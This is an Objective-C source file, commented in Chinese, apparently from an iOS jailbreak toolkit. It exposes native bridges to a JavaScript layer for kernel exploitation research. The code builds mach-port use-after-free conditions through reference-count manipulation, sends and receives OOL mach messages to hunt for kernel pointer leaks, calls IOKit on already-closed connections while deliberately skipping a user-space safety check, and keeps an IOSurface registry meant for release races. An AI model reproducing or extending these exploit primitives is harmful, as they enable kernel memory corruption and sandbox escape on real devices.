// 关键：这些桥拿到的是**原生 mach_port_name_t 数字**，可直接在另一线程对已释放端口发消息，
//       不受 iokitCallNative 的 ryConnProblem 用户态校验拦截 —— 这正是 Tier 1 在 bridge 层被堵、需下探内核层的原因。
// 返回约定：统一返回 long/数字（失败返负 kr 或 0），与已探明的桥形态铁律一致（JS 侧不用 JSON.parse 数字类）。

// 分配一个 receive right，返回 port name（>0 成功；负 = kr 失败）
static long portAllocNative(void) {
    mach_port_name_t name = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &name);
    return (kr == KERN_SUCCESS) ? (long)name : (long)kr;
}
// 给自己注入 send right（name 既是 receive 又是 send），返回 kr
static long portInsertRightNative(long name) {
    return (long)mach_port_insert_right(mach_task_self(), (mach_port_name_t)name, (mach_port_name_t)name, MACH_MSG_TYPE_MAKE_SEND);
}
// 减一次引用（最后一个引用释放 → 内核 ipc_port 析构），返回 kr
static long portDeallocNative(long name) {
    return (long)mach_port_deallocate(mach_task_self(), (mach_port_name_t)name);
}
// 彻底销毁 port（撤销所有 right，制造"已释放端口"），返回 kr
static long portDestroyNative(long name) {
    return (long)mach_port_destroy(mach_task_self(), (mach_port_name_t)name);
}
// 修改引用计数（right: MACH_PORT_RIGHT_*；delta: +1/-1）。经典 UAF 构造：
//   modRefs 把引用减到 0 释放内核对象，另一线程仍持该 send right 名 → 双击释放 / use-after-free。
static long portModRefsNative(long name, int right, int delta) {
    return (long)mach_port_mod_refs(mach_task_self(), (mach_port_name_t)name, (mach_port_right_t)right, delta);
}
// 查端口类型（>0 = live；0/负 = 已释放或 dead name），用于验证竞态结果
static long portTypeNative(long name) {
    mach_port_type_t pt = 0;
    kern_return_t kr = mach_port_type(mach_task_self(), (mach_port_name_t)name, &pt);
    return (kr == KERN_SUCCESS) ? (long)pt : (long)kr;
}
// vm_allocate：返回地址（>0 成功；0 = 失败）
static unsigned long long vmAllocNative(unsigned long long size) {
    vm_address_t addr = 0;
    kern_return_t kr = vm_allocate(mach_task_self(), &addr, (vm_size_t)size, VM_FLAGS_ANYWHERE);
    return (kr == KERN_SUCCESS) ? (unsigned long long)addr : 0;
}
// vm_deallocate，返回 kr
static long vmDeallocNative(unsigned long long addr, unsigned long long size) {
    return (long)vm_deallocate(mach_task_self(), (vm_address_t)addr, (vm_size_t)size);
}

// ============================================================
//  V2.4.35 mach OOL 消息收发桥（Ry-JB 论坛 #22 请求）
//  背景：验证 ipc_kmsg OOL copyout 路径的内核栈泄漏候选，需要在沙盒内完成
//        "自组 mach 消息(含 OOL 描述符)→发送→带超时接收→扫内核指针"。
//  关键订正：mach_msg_timeout 不是导出符号，它是 mach_msg 的第 6 个形参；
//           超时接收 = mach_msg(buf, MACH_RCV_MSG|MACH_RCV_TIMEOUT, 0, size, port, timeoutMs, NULL)。
//  持久缓冲区用已有 vmAlloc（勿重复造轮子）；OOL 描述符 address 指向 vmAlloc 出来的地址。
//  上限 64KB，与 memRead/memWrite 对称；失败返 {ok:false,error}，不崩。
// ============================================================
// hex 串 → NSData（与 memWrite 同套解析：可含空格/换行/0x 前缀，须偶数长度）
static NSData *ryHexToData(NSString *hex) {
    if (![hex isKindOfClass:[NSString class]]) return nil;
    NSString *clean = [[hex stringByReplacingOccurrencesOfString:@" " withString:@""]
                       stringByReplacingOccurrencesOfString:@"\n" withString:@""];
    clean = [clean stringByReplacingOccurrencesOfString:@"\r" withString:@""];
    if ([clean hasPrefix:@"0x"] || [clean hasPrefix:@"0X"]) clean = [clean substringFromIndex:2];
    clean = [clean stringByReplacingOccurrencesOfString:@"0x" withString:@""];
    if (clean.length < 2 || (clean.length % 2) != 0) return nil;
    NSMutableData *md = [NSMutableData dataWithCapacity:clean.length / 2];
    for (NSUInteger i = 0; i + 1 < clean.length; i += 2) {
        unsigned int b = 0;
        if (![[NSScanner scannerWithString:[clean substringWithRange:NSMakeRange(i, 2)]] scanHexInt:&b]) return nil;
        unsigned char c = (unsigned char)b; [md appendBytes:&c length:1];
    }
    return md;
}
// 发送：bufHex = 完整 mach 消息字节（头+描述符+内联；OOL 负载地址由调用方用 vmAlloc 填进描述符）。
//   port>0 时以其为准覆盖 msgh_remote_port（防御性）；size 必须 20..65536。
static NSString *machMsgSendNative(long port, NSString *bufHex, unsigned long long size) {
    NSData *b = ryHexToData(bufHex);
    if (!b || b.length < 20 || size < 20 || size > 65536)
        return @"{\"ok\":false,\"error\":\"bad msg: size 需 20..65536 且 bufHex 为偶数 hex\"}";
    if (b.length < (NSUInteger)size) size = (unsigned long long)b.length;
    NSMutableData *mb = [NSMutableData dataWithData:b];
    mach_msg_header_t *h = (mach_msg_header_t *)[mb mutableBytes];
    h->msgh_size = (mach_msg_size_t)size;
    if (port > 0) h->msgh_remote_port = (mach_port_name_t)port;
    mach_msg_return_t kr = mach_msg(h, MACH_SEND_MSG, (mach_msg_size_t)size, 0,
                                    MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    return [NSString stringWithFormat:@"{\"ok\":%d,\"kr\":%d}", kr == MACH_MSG_SUCCESS, (int)kr];
}
// 接收（超时版）：timeoutMs 到期返回 MACH_RCV_TIMED_OUT(0x10000003)，不挂死 eval 线程。
static NSString *machMsgRecvNative(long port, unsigned long long size, long timeoutMs) {
    if (size == 0 || size > 65536) return @"{\"ok\":false,\"error\":\"bad size: 1..65536\"}";
    void *buf = calloc(1, (size_t)size);
    if (!buf) return @"{\"ok\":false,\"error\":\"alloc fail\"}";
    mach_msg_return_t kr = mach_msg((mach_msg_header_t *)buf,
        MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, (mach_msg_size_t)size,
        (mach_port_name_t)port, (mach_msg_timeout_t)timeoutMs, MACH_PORT_NULL);
    NSData *d = [NSData dataWithBytes:buf length:(NSUInteger)size];
    free(buf);
    return [NSString stringWithFormat:@"{\"ok\":%d,\"kr\":%d,\"buf\":\"%@\"}",
            kr == MACH_MSG_SUCCESS, (int)kr, [d base64EncodedStringWithOptions:0]];
}

// ============================================================
//  V2.4.36 结构化 OOL mach 消息封装（Ry-JB 论坛 #24 P1，承接 #22 缺口②）
//  为什么新增而不是改 machMsgSend/Recv：旧签名 (port,hex,size) 已被 #22 V2–V4
//  回归脚本使用，保持兼容；新封装专门解决"调用方自己拼 12B ool descriptor 太易错"。
//  xnu LP64 布局（message.h 已核对，勿凭记忆改）：
//    mach_msg_header_t          = 24B {bits,size,remote,local,voucher,id}
//    mach_msg_body_t            =  4B {descriptor_count}
//    mach_msg_ool_descriptor_t  = 16B {void*address(8), deallocate:8,copy:8,pad1:8,type:8, size(4)}
//    MACH_MSG_OOL_DESCRIPTOR=1 / MACH_MSG_PHYSICAL_COPY=0 / MACH_MSGH_BITS_COMPLEX=0x80000000U
//  ★ 关键：用 struct 赋值后 memcpy 到精确偏移，不让编译器为 descriptor 数组插 padding
//    （header 24 + body 4 = 28，天然 8 对齐；ool 数组紧随其后，每 16B 一条）。
//  安全：ool.addr 用十六进制串（与 memAlloc/memWrite 一致），必须 <2^53（JS Number 安全）；
//        发送用 MACH_SEND_MSG 不 deallocate（descriptor.deallocate=0，避免内核回收 memAlloc 的页）；
//        接收用 MACH_RCV_MSG|MACH_RCV_TIMEOUT，超时返 0x10000003 不挂 eval；整编上限 64KB。
// ============================================================
static NSString *ryMachKrName(int kr) {
    switch ((mach_msg_return_t)kr) {
        case MACH_MSG_SUCCESS:          return @"MACH_MSG_SUCCESS";
        case MACH_RCV_TIMED_OUT:        return @"MACH_RCV_TIMED_OUT";
        case MACH_RCV_INTERRUPTED:      return @"MACH_RCV_INTERRUPTED";
        case MACH_RCV_PORT_DIED:        return @"MACH_RCV_PORT_DIED";
        case MACH_RCV_HEADER_ERROR:     return @"MACH_RCV_HEADER_ERROR";
        case MACH_RCV_BODY_ERROR:       return @"MACH_RCV_BODY_ERROR";
        case MACH_RCV_TOO_LARGE:        return @"MACH_RCV_TOO_LARGE";
        case MACH_SEND_TIMED_OUT:       return @"MACH_SEND_TIMED_OUT";
        case MACH_SEND_INTERRUPTED:     return @"MACH_SEND_INTERRUPTED";
        case MACH_SEND_INVALID_DEST:    return @"MACH_SEND_INVALID_DEST";
        case MACH_SEND_TOO_LARGE:       return @"MACH_SEND_TOO_LARGE";
        case MACH_SEND_MSG_TOO_SMALL:   return @"MACH_SEND_MSG_TOO_SMALL";
        case KERN_INVALID_ARGUMENT:     return @"KERN_INVALID_ARGUMENT";
        case KERN_INVALID_ADDRESS:      return @"KERN_INVALID_ADDRESS";
        case KERN_PROTECTION_FAILURE:   return @"KERN_PROTECTION_FAILURE";
        default:                        return @"UNKNOWN";
    }
}
// opts: {port:number, msghId?:number(默认 0x4f4c), ool:[{addr:"0x…", size:number}], timeoutMs?:number}
// ool 项最多 8 条，size 1..65536，整条消息 <= 64KB。addr 必须是可写用户地址（一般 memAlloc 得来）。
static NSString *machMsgSendOolNative(NSDictionary *opts) {
    if (![opts isKindOfClass:[NSDictionary class]])
        return @"{\"ok\":false,\"error\":\"opts must be an object {port,msghId?,ool:[{addr,size}],timeoutMs?}\"}";
    long port = [opts[@"port"] longValue];
    if (port <= 0) return @"{\"ok\":false,\"error\":\"port must be >0 (portAlloc+portInsertRight 自环)\"}";
    NSArray *ool = opts[@"ool"];
    if (![ool isKindOfClass:[NSArray class]] || ool.count == 0 || ool.count > 16)
        return @"{\"ok\":false,\"error\":\"ool must be an array of 1..16 {addr,size} entries\"}";
    const NSUInteger HK = sizeof(mach_msg_header_t);   // 24 (LP64)
    const NSUInteger BK = sizeof(mach_msg_body_t);     // 4
    const NSUInteger DK = sizeof(mach_msg_ool_descriptor_t); // 16 (LP64)
    NSUInteger total = HK + BK + DK * ool.count;
    if (total > 65536) return @"{\"ok\":false,\"error\":\"message too large (>64KB)\"}";
    NSMutableData *mb = [NSMutableData dataWithLength:total];
    unsigned char *base = (unsigned char *)[mb mutableBytes];
    memset(base, 0, total);
    mach_msg_header_t hdr; memset(&hdr, 0, sizeof(hdr));
    hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, MACH_MSG_TYPE_MAKE_SEND) | MACH_MSGH_BITS_COMPLEX;
    hdr.msgh_size = (mach_msg_size_t)total;
    hdr.msgh_remote_port = (mach_port_t)port;
    // local port 留给调用方在 opts.remotePort 指定（可选）；自发自收时用同一个 port 也合法
    long localP = [opts[@"localPort"] longValue];
    hdr.msgh_local_port = (localP > 0) ? (mach_port_t)localP : MACH_PORT_NULL;
    hdr.msgh_id = (mach_msg_id_t)(opts[@"msghId"] ? [opts[@"msghId"] longValue] : 0x4f4c);
    memcpy(base, &hdr, HK);
    mach_msg_body_t body; memset(&body, 0, sizeof(body));
    body.msgh_descriptor_count = (mach_msg_size_t)ool.count;
    memcpy(base + HK, &body, BK);
    NSUInteger i = 0;
    for (id item in ool) {
        if (![item isKindOfClass:[NSDictionary class]])
            return @"{\"ok\":false,\"error\":\"ool entry must be {addr,size}\"}";
        NSString *addrHex = item[@"addr"];
        // 地址解析：不用 objcHexToPtr（定义在 1325 行之后，此处直接调会触发
        // -Werror=implicit-function-declaration）。也不能用 ryHexToData——它要求偶数长度，
        // 而实际地址串形如 "0x118924000"（去掉 0x 后 9 位奇数）会返回 nil。
        // 用 strtoull 严格解析：必须 0x 前缀 + 全 hex + 16 位以内，溢出/非法一律拒绝。
        unsigned long long addr = 0;
        const char *cs = [addrHex isKindOfClass:[NSString class]] ? [addrHex UTF8String] : NULL;
        if (!cs || strncmp(cs, "0x", 2) != 0 || strlen(cs) < 3 || strlen(cs) > 18) {
            return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"ool[%lu] bad addr (need 0x… hex, <=16 digits)\"}", (unsigned long)i];
        }
        char *endp = NULL;
        errno = 0;
        addr = strtoull(cs + 2, &endp, 16);
        if (errno == ERANGE || endp == cs + 2 || *endp != '\0') {
            return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"ool[%lu] bad addr (strtoull reject)\"}", (unsigned long)i];
        }
        unsigned long long sz = [item[@"size"] unsignedLongLongValue];
        if (addr == 0) {
            return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"ool[%lu] bad addr (need 0x… hex)\"}", (unsigned long)i];
        }
        if (sz == 0 || sz > 65536) {
            return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"ool[%lu] size must be 1..65536\"}", (unsigned long)i];
        }
        mach_msg_ool_descriptor_t d; memset(&d, 0, sizeof(d));
        d.address = (void *)(uintptr_t)addr;
        // deallocate / copy 暴露为可选项（#24 研究需对位语义），默认维持安全值：
        //   deallocate 默认 0（不交内核回收，调用方 memFree 自己管）——设 1 时内核会回收该页，
        //     之后别再 memFree，否则 double-free；这是研究所需的危险操作，故显式 opt-in。
        //   copy 默认 MACH_MSG_PHYSICAL_COPY(0)；可传 MACH_MSG_VIRTUAL_COPY(1)/ALLOCATE(2) 测语义分歧。
        unsigned long long dealloc = [item[@"deallocate"] unsignedLongLongValue];
        unsigned long long copyOpt = [item[@"copy"] unsignedLongLongValue];
        d.deallocate = (dealloc ? 1 : 0);
        d.copy = (mach_msg_copy_options_t)(copyOpt <= 3 ? copyOpt : MACH_MSG_PHYSICAL_COPY);
        d.type = MACH_MSG_OOL_DESCRIPTOR;
        d.size = (mach_msg_size_t)sz;
        memcpy(base + HK + BK + DK * i, &d, DK);
        i++;
    }
    long timeoutMs = [opts[@"timeoutMs"] longValue];
    mach_msg_timeout_t to = (timeoutMs > 0) ? (mach_msg_timeout_t)timeoutMs : MACH_MSG_TIMEOUT_NONE;
    mach_msg_option_t option = MACH_SEND_MSG | ((timeoutMs > 0) ? MACH_SEND_TIMEOUT : 0);
    mach_msg_return_t kr = mach_msg((mach_msg_header_t *)base, option,
                                    (mach_msg_size_t)total, 0, MACH_PORT_NULL, to, MACH_PORT_NULL);
    return [NSString stringWithFormat:
            @"{\"ok\":%d,\"kr\":%d,\"krName\":\"%@\",\"sentSize\":%lu,\"oolCount\":%lu}",
            kr == MACH_MSG_SUCCESS, (int)kr, ryMachKrName((int)kr),
            (unsigned long)total, (unsigned long)ool.count];
}
// opts: {port:number, maxSize:number(20..65536), timeoutMs:number(1..60000)}
// 返回整条消息 base64 + 按 descriptor 抽出的每个 OOL 区 {b64,size,type}。
static NSString *machMsgRecvOolNative(NSDictionary *opts) {
    if (![opts isKindOfClass:[NSDictionary class]])
        return @"{\"ok\":false,\"error\":\"opts must be an object {port,maxSize,timeoutMs}\"}";
    long port = [opts[@"port"] longValue];
    unsigned long long maxSize = [opts[@"maxSize"] unsignedLongLongValue];
    long timeoutMs = [opts[@"timeoutMs"] longValue];
    if (port <= 0) return @"{\"ok\":false,\"error\":\"port must be >0\"}";
    if (maxSize < 20 || maxSize > 65536) return @"{\"ok\":false,\"error\":\"maxSize must be 20..65536\"}";
    if (timeoutMs <= 0 || timeoutMs > 60000) return @"{\"ok\":false,\"error\":\"timeoutMs must be 1..60000\"}";
    void *buf = calloc(1, (size_t)maxSize);
    if (!buf) return @"{\"ok\":false,\"error\":\"alloc fail\"}";
    mach_msg_return_t kr = mach_msg((mach_msg_header_t *)buf,
        MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, (mach_msg_size_t)maxSize,
        (mach_port_t)port, (mach_msg_timeout_t)timeoutMs, MACH_PORT_NULL);
    NSMutableString *out = [NSMutableString stringWithCapacity:256];
    [out appendFormat:@"{\"ok\":%d,\"kr\":%d,\"krName\":\"%@\"",
        kr == MACH_MSG_SUCCESS, (int)kr, ryMachKrName((int)kr)];
    if (kr == MACH_MSG_SUCCESS) {
        mach_msg_header_t hdr; memcpy(&hdr, buf, sizeof(hdr));
        NSUInteger msgSize = hdr.msgh_size;
        if (msgSize > (NSUInteger)maxSize) msgSize = (NSUInteger)maxSize;
        NSData *whole = [NSData dataWithBytes:buf length:msgSize];
        [out appendFormat:@",\"buf\":\"%@\",\"msgSize\":%lu,\"msghId\":%d,\"complex\":%d",
            [whole base64EncodedStringWithOptions:0], (unsigned long)msgSize,
            (int)hdr.msgh_id, (hdr.msgh_bits & MACH_MSGH_BITS_COMPLEX) ? 1 : 0];
        NSMutableArray *descs = [NSMutableArray array];
        const NSUInteger HK = sizeof(mach_msg_header_t), BK = sizeof(mach_msg_body_t);
        const NSUInteger DK = sizeof(mach_msg_ool_descriptor_t);
        NSUInteger rawDescCount = 0;
        if ((hdr.msgh_bits & MACH_MSGH_BITS_COMPLEX) && msgSize >= HK + BK) {
            mach_msg_body_t body; memcpy(&body, (unsigned char *)buf + HK, BK);
            rawDescCount = body.msgh_descriptor_count;
            NSUInteger n = rawDescCount;
            if (n > 16) n = 16;  // 防越界：桥侧最多解析 16 条；原始 descriptorCount 末尾如实回传
            for (NSUInteger i = 0; i < n; i++) {
                NSUInteger off = HK + BK + DK * i;
                if (off + DK > msgSize) break;
                mach_msg_ool_descriptor_t d; memcpy(&d, (unsigned char *)buf + off, DK);
                NSMutableDictionary *dm = [NSMutableDictionary dictionary];
                dm[@"type"] = @((unsigned)d.type);
                dm[@"size"] = @((unsigned long long)d.size);
                // ★ 勘误 2（#24 comment #37 真机 V1）：OOL payload **不在接收缓冲 buf 内**！
                //   xnu copyout 路径把内核 vm_map_copy_t 转成**独立新分配的用户 VM 区**，
                //   并把 d.address 重写指向那里（接收方拥有该区、用后 vm_deallocate）。
                //   所以绝不能拿 [buf, buf+maxSize) 当 payload 边界——那是 comment #36 的错误假设，
                //   真机 maxSize 2048→65536 无变化即证。正确做法：直接用内核重写后的 d.address，
                //   用 vm_read 读（自带可读性门禁，读不到返 kr，不崩），size 上限 64KB 防滥用。
                if (d.type == MACH_MSG_OOL_DESCRIPTOR && d.address && d.size > 0 && d.size <= 65536) {
                    vm_offset_t pdata = 0; mach_msg_type_number_t pcount = 0;
                    kern_return_t prk = vm_read(mach_task_self(), (mach_vm_address_t)d.address,
                                                (vm_size_t)d.size, &pdata, &pcount);
                    if (prk == KERN_SUCCESS && pcount >= (mach_msg_type_number_t)d.size) {
                        NSData *payload = [NSData dataWithBytes:(const void *)pdata length:d.size];
                        dm[@"b64"] = [payload base64EncodedStringWithOptions:0];
                        dm[@"addr"] = [NSString stringWithFormat:@"0x%llx", (unsigned long long)(uintptr_t)d.address];
                        // 只释放 vm_read 自己分配的临时副本；d.address 那块是内核 vm_map_copyout
                        // 给接收方的独立用户区，**所有权归调用方**（研究里可能要 memRead 它扫内核指针、
                        // 或自己 vmDeallocate 测 deallocate 语义）——桥不擅自回收，回传 addr 让调用方处置。
                        vm_deallocate(mach_task_self(), pdata, pcount);
                    } else {
                        dm[@"note"] = [NSString stringWithFormat:@"ool vm_read failed kr=0x%x", prk];
                    }
                } else if (d.type == MACH_MSG_OOL_DESCRIPTOR) {
                    dm[@"note"] = (d.address == 0) ? @"ool address rewritten to NULL (size=0?)"
                                : @"ool size out of range 1..65536";
                }
                [descs addObject:dm];
            }
        }
        NSData *jd = [NSJSONSerialization dataWithJSONObject:descs options:0 error:nil];
        NSString *js = jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"[]";
        [out appendFormat:@",\"ool\":%@,\"descriptorCount\":%lu,\"parsedCount\":%lu",
            js, (unsigned long)rawDescCount, (unsigned long)descs.count];
    }
    [out appendString:@"}"];
    free(buf);
    return out;
}

// ★ 打通 Tier 1 内核竞态：直接对 port name 发 IOConnectCallMethod，**跳过 ryConnProblem 用户态体检**。
//   使用侧拿"已 iokitClose 的 conn 数字"强行发内核调用 → 内核 ipc_port 已释放仍被 send-right 解引用 → UAF。
//   返回对象 {ret, ok, outputs, inCount}（与 iokitCall 形态一致，JS 侧取 .ret/.ok）。
static NSDictionary *iokitCallPortNative(long conn, uint32_t selector, NSArray *inputs) {
    uint64_t in[16] = {0}; uint32_t inCnt = 0;
    if ([inputs isKindOfClass:[NSArray class]]) {
        for (NSUInteger i = 0; i < inputs.count && inCnt < 16; i++) {
            id v = inputs[i];
            if ([v isKindOfClass:[NSNumber class]]) in[inCnt++] = [v unsignedLongLongValue];
        }
    }
    uint64_t out[16] = {0}; uint32_t outCnt = 16;
    kern_return_t kr = IOConnectCallMethod((io_connect_t)conn, selector, in, inCnt, NULL, 0, out, &outCnt, NULL, NULL);
    NSMutableArray *oa = [NSMutableArray arrayWithCapacity:outCnt];
    for (uint32_t i = 0; i < outCnt; i++) [oa addObject:@(out[i])];
    return @{@"ret":@((long)kr), @"outputs":oa, @"inCount":@(inCnt), @"ok":@(kr == KERN_SUCCESS)};
}

// 读 sysctl (by name)。字符串型返回 NSString，整数型返回 NSNumber。
// 失败返回 "[sysctlGet error] 名字/errno 说明"（Bug6：不再只回 "<sysctl err N>"）。
// 关键用途: kern.bootargs(看 AMFI/sandbox 例外痕迹) / kern.version(内核版本) / hw.*。
static id sysctlGetNative(NSString *name) {
    if (![name isKindOfClass:[NSString class]] || name.length == 0)
        return ryPrimErr(@"sysctlGet", @"name must be a non-empty string, e.g. \"kern.version\" / \"kern.bootargs\" / \"hw.memsize\"");
    const char *cname = [name UTF8String];
    size_t len = 0;
    if (sysctlbyname(cname, NULL, &len, NULL, 0) != 0) {
        int e0 = errno;
        long long lval = 0; size_t llen = sizeof(lval);
        if (sysctlbyname(cname, &lval, &llen, NULL, 0) == 0) return @(lval);
        int ival = 0; size_t ilen = sizeof(ival);
        if (sysctlbyname(cname, &ival, &ilen, NULL, 0) == 0) return @(ival);
        NSString *why = ryErrnoName(e0);
        return ryPrimErr(@"sysctlGet", [NSString stringWithFormat:
                @"unknown name \"%@\" (errno %d%@); 名字必须真实存在，可用 sysctlGet(\"kern.version\") 先验证桥通不通",
                name, e0, why ? [@" " stringByAppendingString:why] : @""]);
    }
    if (len == 0)
        return ryPrimErr(@"sysctlGet", [NSString stringWithFormat:@"\"%@\" 存在但长度为 0（无可读值）", name]);
    NSMutableData *buf = [NSMutableData dataWithLength:len];
    if (sysctlbyname(cname, [buf mutableBytes], &len, NULL, 0) != 0) {
        int e1 = errno;
        NSString *why = ryErrnoName(e1);
        return ryPrimErr(@"sysctlGet", [NSString stringWithFormat:@"读 \"%@\" 失败 (errno %d%@)", name, e1,
                                        why ? [@" " stringByAppendingString:why] : @""]);
    }
    char *c = (char *)[buf mutableBytes];
    BOOL printable = YES;
    for (size_t i = 0; i + 1 < len; i++) {
        unsigned char ch = (unsigned char)c[i];
        if (ch == 0) break;
        if (ch < 0x20 && ch != '\t' && ch != '\n') { printable = NO; break; }
        if (ch >= 0x7f) { printable = NO; break; }
    }
    if (printable) {
        NSString *s = [[NSString alloc] initWithBytes:c length:strlen(c) encoding:NSUTF8StringEncoding];
        return s ?: [NSString stringWithFormat:@"<len=%zu non-utf8>", len];
    }
    return [NSString stringWithFormat:@"<binary len=%zu>", len];
}

static NSString *getEntitlementsStr(void) {
    // iOS 无 SecCode 公共 API（macOS 专有）；改为直接读主可执行文件 __TEXT,__entitlements 段
    // （CS_Entitlements blob：magic 0xfade7171 + length + 二进制 plist）。免费侧载包签名后此处有真实 entitlements；未签名包无段则优雅返回。
    unsigned long size = 0;
    const void *data = getsectiondata(&_mh_execute_header, "__TEXT", "__entitlements", &size);
    if (!data) data = getsectiondata(&_mh_execute_header, "__LINKEDIT", "__entitlements", &size);
    // codesign 后 entitlements 在 __LINKEDIT 的签名 blob 里（magic 0xfade7171），无命名段 → 扫描 blob
    if (!data || size == 0) {
        unsigned long lsz = 0;
        char *ld = getsegmentdata(&_mh_execute_header, "__LINKEDIT", &lsz);
        if (ld && lsz > 8) {
            const uint8_t *b = (const uint8_t *)ld;
            for (unsigned long off = 0; off + 8 <= lsz; off++) {
                if (b[off]==0xfa && b[off+1]==0xde && b[off+2]==0x71 && b[off+3]==0x71) {
                    uint32_t blen = ((uint32_t)b[off+4]<<24)|((uint32_t)b[off+5]<<16)|((uint32_t)b[off+6]<<8)|b[off+7];
                    if (blen > 8 && off + blen <= lsz) { data = b + off + 8; size = blen - 8; break; }
                }
            }
        }
    }
    if (!data || size == 0)
        return @"[getEntitlements] no __entitlements section (unsigned build / none embedded)";
    const uint8_t *p = (const uint8_t*)data;
    uint32_t magic = (size>=4) ? ((uint32_t)p[0]<<24 | (uint32_t)p[1]<<16 | (uint32_t)p[2]<<8 | p[3]) : 0;
    const uint8_t *plist;
    unsigned long plistLen;
    if (magic == 0xfade7171 && size >= 8) {   // CSMAGIC_ENTITLEMENTS
        plist = p + 8; plistLen = size - 8;
    } else {
        plist = p; plistLen = size;
    }
    if (plistLen == 0) return @"[getEntitlements] empty";
    NSData *pd = [NSData dataWithBytes:plist length:plistLen];
    CFErrorRef e = NULL;
    CFPropertyListRef pl = CFPropertyListCreateWithData(kCFAllocatorDefault, (__bridge CFDataRef)pd, kCFPropertyListImmutable, NULL, &e);
    if (!pl) { if(e) CFRelease(e); return @"[getEntitlements] plist parse failed"; }
    CFDataRef xml = CFPropertyListCreateData(kCFAllocatorDefault, pl, kCFPropertyListXMLFormat_v1_0, 0, NULL);
    CFRelease(pl);
    if (!xml) return @"[getEntitlements] xml serialize failed";
    NSString *s = [[NSString alloc] initWithData:(__bridge NSData*)xml encoding:NSUTF8StringEncoding];
    CFRelease(xml);
    return s ?: @"[getEntitlements] empty string";
}

#pragma mark - IOSurface (内核相邻面)
static NSString *iosurfaceProbeStr(void) {
    NSMutableString *s=[NSMutableString string];
    // 直接用 CFSTR 字面量作 key，避免依赖 IOSurface.framework 导出的 kIOSurface* 常量符号
    NSDictionary *props=@{
        (__bridge id)CFSTR("IOSurfaceWidth"):@(4),
        (__bridge id)CFSTR("IOSurfaceHeight"):@(4),
        (__bridge id)CFSTR("IOSurfaceBytesPerElement"):@(4),
        (__bridge id)CFSTR("IOSurfaceBytesPerRow"):@(16)
    };
    IOSurfaceRef surf=IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (surf) {
        [s appendFormat:@"CREATE_OK width=%d height=%d allocSize=%llu\n",
              (int)IOSurfaceGetWidth(surf), (int)IOSurfaceGetHeight(surf),
              (unsigned long long)IOSurfaceGetAllocSize(surf)];
        void *m=IOSurfaceGetBaseAddress(surf);
        if (m) { memset(m, 0xAB, 4*4*4); [s appendString:@"MAP_OK baseWritable=YES\n"]; }
        CFRelease(surf);
    } else {
        [s appendFormat:@"CREATE_FAILED %@\n",
              ryPrimErr(@"iosurfaceProbe", @"IOSurfaceCreate 返回 NULL；探针写死的 props 为 {Width:4,Height:4,BytesPerElement:4,BytesPerRow:16}，失败说明本进程拿不到 IOSurface（沙盒/框架不可用），不是参数问题")];
    }
    return s;
}

#pragma mark - IOSurface 框架层 UAF 驱动桥 (A1 / 乙路线)
// 持久注册表: 让 JS 创建的 surface 跨调用存活, 可对其做 set/get value + release 竞态。
static NSMutableDictionary<NSNumber*, id> *gSurfRegistry = nil;
static int gSurfNextHandle = 1;
// V2.4.28: Lock 令牌表（handle → 栈，元素 [options, seed]）。
//   IOSurfaceUnlock 的第三参必须回传 Lock 产出的 seed，否则解锁语义不对（锁计数泄漏）。
//   栈而非单值：IOSurface 的 Lock 是可嵌套的（同一 surface 可多次 Lock）。
//   生命周期与句柄绑定：release 时一并清掉，避免残留令牌指向已释放 surface。
static NSMutableDictionary<NSNumber*, NSMutableArray*> *gSurfLockTok = nil;

// 返回：>0 持久句柄；失败返回 "[iosurfaceCreate error] …" 字符串（Bug6：原来只回 -1，看不出是哪种参数错）
static id iosurfaceCreateNative(NSDictionary *props) {
    if (props != nil && ![props isKindOfClass:[NSDictionary class]])
        return ryPrimErr(@"iosurfaceCreate", @"props must be an object (省略也行)，键示例 {IOSurfaceWidth:4, IOSurfaceHeight:4, IOSurfaceBytesPerElement:4}");
    if (!gSurfRegistry) gSurfRegistry = [NSMutableDictionary dictionary];
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)(props ?: @{}));
    if (!surf)
        return ryPrimErr(@"iosurfaceCreate", @"IOSurfaceCreate 返回 NULL —— props 缺必需键或值非法；"
                         @"最小可用集 {IOSurfaceWidth:4, IOSurfaceHeight:4, IOSurfaceBytesPerElement:4, IOSurfaceBytesPerRow:16}");
    NSNumber *h = @(gSurfNextHandle++);
    gSurfRegistry[h] = (__bridge_transfer id)surf; // ARC 接管所有权, 安全持有
    return h;
}
static id iosurfaceGetIDNative(NSNumber *handle) {
    if (!gSurfRegistry) return ryPrimErr(@"iosurfaceGetID", @"本进程还没创建过任何 surface（注册表为空），先 iosurfaceCreate(props)");
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return ryPrimErr(@"iosurfaceGetID", [NSString stringWithFormat:
                        @"unknown handle %@；句柄由 iosurfaceCreate()/iosurfaceLookup() 返回（本进程内有效，重启即失效）", handle]);
    return @((unsigned int)IOSurfaceGetID(surf));
}
static NSString *iosurfaceSetValueNative(NSNumber *handle, NSString *key, NSString *value) {
    if (!gSurfRegistry) return ryPrimErr(@"iosurfaceSetValue", @"本进程还没创建过任何 surface，先 iosurfaceCreate(props)");
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return ryPrimErr(@"iosurfaceSetValue", [NSString stringWithFormat:
                        @"unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle]);
    NSString *k = key.length ? key : @"k";
    // 支持 base64 -> CFData (构造大/畸形值), 否则 CFString
    NSData *d = [[NSData alloc] initWithBase64EncodedString:(value?:@"") options:0];
    CFTypeRef v;
    if (d && d.length > 0) v = (__bridge CFTypeRef)d; else v = (__bridge CFTypeRef)(value?:@"");
    IOSurfaceSetValue(surf, (__bridge CFStringRef)k, v);
    return @"[set] ok";
}
